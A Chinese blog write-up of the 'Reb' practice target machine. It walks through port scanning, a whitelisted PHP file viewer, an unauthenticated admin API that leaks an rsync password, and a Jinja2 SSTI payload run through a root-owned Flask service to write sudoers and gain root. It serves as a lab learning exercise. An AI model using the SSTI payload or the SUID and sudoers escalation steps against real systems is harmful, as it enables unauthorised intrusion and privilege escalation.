---
title: "Reb 靶机 Writeup"
date: 2026-11-15T16:10:00+08:00
lastmod: 2026-11-15T16:10:00+08:00
draft: false
description: "Reb 靶机：文件读取白名单绕过思路、/admin/api/servers 泄露 rsync 凭证拿 user flag，最后通过 5000 端口 Jinja2 SSTI 以 root 权限写 sudoers 提权"
tags: ["靶机", "SSTI"]
categories: ["技术笔记"]
---

nmap扫了下端口有22 80 5000。80是个HTTP服务，5000 是个什么 upnp 哦搜一下然后开80老三样有个file.php

```tex
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
5000/tcp open  upnp
```

nmap的结果，这个 upnp 先不管，看 5000 这个端口的样子很像 Python 起的应用。

![image-20261115131430790](image-20261115131430790.png)



Apache 2.4.68 是个安全版本就别想一把嗦了../../../../etc/passwd

```tex
Access denied: path not in whitelist
```

返回这样一句话说明有白名单而且这个地方应该是由后端判断JS也没有什么东西。嘶跟自己博弈了半天结果可以直接读/etc/passwd。

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin
dhcpcd:x:100:65534:DHCP Client Daemon:/usr/lib/dhcpcd:/bin/false
systemd-timesync:x:991:991:systemd Time Synchronization:/:/usr/sbin/nologin
messagebus:x:990:990:System Message Bus:/nonexistent:/usr/sbin/nologin
sshd:x:989:65534:sshd user:/run/sshd:/usr/sbin/nologin
denghan:x:1000:1000::/home/denghan:/bin/bash
```

有个denghan的用户，/usr/sbin/nologin 跑web服务的这个用户不能登录试了试/etc/shadow不行。那就看另一边的5000的口同时扫出admin目录

![image-20261115135517116](image-20261115135517116.png)

app.js被删了。一筹莫展的时候回到主页又看了眼

![image-20261115135751094](image-20261115135751094.png)

![image-20261115140228027](image-20261115140228027.png)

而且说凭证还留着那可能有admin未授权访问后台但是/admin一直转。emmm他有遗留的js就说明和后端可能有/api或者/admin/api或者/about/api之类的交互那么我最后也没fuzz出来结果就问了问某包然后终于找到/admin/api/servers。里面有ssh的账号。

```json
{
  "servers": [
    {
      "default": false,
      "enabled": true,
      "extra": {
        "key_file": "/home/denghan/.ssh/deploy_key",
        "password": "AS55tFziNPsMKqp7UYCB"
      },
      "id": "production",
      "name": "production",
      "name_i18n": {

      },
      "short_target": "denghan@10.10.0.50 via rsync",
      "target": "rsync://denghan@10.10.0.50/var/www/rebnotes"
    }
  ]
}
```

user.txt：flag{user-ed4aa79e1cf72be33444df122dc8f896}

`find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \;`找suid和sudo。

![image-20261115142517719](image-20261115142517719.png)

未果，这时候想到80的file可以直接读取/etc/passwd那么也许该从这里下手。那么就找源码，忘了之前有个这个`/var/www/rebnotes`

```shell
cat file.php 
<?php
// Reb internal file viewer (legacy)
$allowed = array("/etc/passwd", "/home/denghan/user.txt");
$file = isset($_GET["file"]) ? $_GET["file"] : "";

header("Content-Type: text/plain; charset=utf-8");

if ($file === "") {
    echo "file viewer - usage: file.php?file=<path>\n";
    exit;
}
if (!in_array($file, $allowed, true)) {
    http_response_code(403);
    echo "Access denied: path not in whitelist\n";
    exit;
}
if (!is_readable($file)) {
    http_response_code(404);
    echo "Not found or not readable\n";
    exit;
}
echo file_get_contents($file);
```

原来第一个flag直接就能读。与此同时幻想破灭，不能搞这儿。那只能看后台的源码了。![image-20261115144647433](image-20261115144647433.png)

有templates说明可能有模板注入改layout.html吧毕竟其他俩都extends的它。其实还想了下能不能copyfail和dirtydrag一把嗦结果是debian。但是模板注入拿到的RCE权限只能是denghan吧，嘶一时间想不到了。ps aux发现是root起的5000端口的服务。

![image-20261115154045838](image-20261115154045838.png)

那也就是说我们写SSTI实际执行的是root。打开hackbar内置的payload直接中`{{cycler.__init__.__globals__.__builtins__['__import__']('os').popen('ls').read()}}`。CTF的话直接cat /root/root.txt

![image-20261115160635287](image-20261115160635287.png)

改uid容易出问题所以写sudoer。观看了别人的思路有写chmod 4755 /bin/bash的写SUID然后bash -p。我想不到这个

![image-20261115161219617](image-20261115161219617.png)